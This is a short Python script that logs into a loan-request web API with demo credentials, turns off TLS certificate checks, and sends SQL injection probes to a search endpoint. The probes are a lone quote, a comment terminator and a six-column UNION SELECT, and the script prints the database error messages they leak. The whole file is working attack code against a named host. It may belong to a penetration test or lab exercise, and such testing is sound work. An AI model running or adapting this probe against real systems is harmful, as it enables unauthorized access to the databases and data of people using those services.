import requests, urllib3
urllib3.disable_warnings()
s = requests.Session(); s.verify = False
base = "https://s15.loan.flexicred.world"

r = s.post(f"{base}/api/auth/login",
           json={"username":"demo","password":"DemoPass123!","admin":False})
print("login:", r.status_code)

for q in ["'", "test'-- -", "test' UNION SELECT 1,2,3,4,5,6-- -"]:
    r = s.get(f"{base}/api/requests/search", params={"q": q})
    body = r.text
    if r.status_code == 500:
        import json
        msg = json.loads(body).get("message", "")
        print(f"q={q!r:45} -> {r.status_code} SQLi: {msg[:90]}")
    else:
        print(f"q={q!r:45} -> {r.status_code} {body[:80]}")
